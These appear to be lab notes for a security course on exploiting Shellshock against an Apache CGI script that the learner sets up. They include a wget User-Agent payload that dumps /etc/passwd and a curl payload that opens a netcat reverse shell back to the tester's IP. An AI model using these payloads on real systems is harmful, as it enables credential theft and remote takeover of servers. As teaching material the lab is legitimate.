**Test if Target is vulnerable**

- Create variable with a function as a string

`var_function='() { echo 'shellshock';}'`

- Pass function to a child shell

$`export var_function`

$`bash`

bash-3.2$`var_function`

You should see it echo shellshock. If it does, the machine is vulnerable

**How To Set Up Apache CGI**

- Edit /etc/apache2/apache2.conf

`ScriptAlias /cgi-bin/ /usr/lib/cgi-bin/`

`<Directory "/usr/lib/cgi-bin">`

`Options +ExecCGI`

`AddHandler cgi-script .cgi`

`Options FollowSymLinks`

`</Directory>`

- Create a sec335.cgi file in /usr/lib/cgi-bin

`#!/bin/bash`

`echo "Content-type: text/plain"`

`echo`

`echo "The Time is:"`

`date`

- Restart Apache

`/etc/init.d/apache2 restart`

- Use curl to test access to the server

`curl -v http://your-ip/cgi-bin/sec335.cgi`

**WGET /etc/passwd Shellshock Exploit**

- Send WGET request to test shellshock / This should download target1's etc/passwd file

`wget -U "() { test;};echo \"Content-type: text/plain\"; echo; echo; /bin/cat /etc/passwd" http://your-ip/cgi-bin/sec335.cgi`

**Remote Shell With Curl and Netcat**

- In one window do a curl to start a reverse shell

`curl -v http://target-ip/cgi-bin/sec335.cgi -A "() { test;};/bin/nc your-ip 4444 -e /bin/bash"`

- In another window use netcat to create a listener

`nc -lnvp 4444`
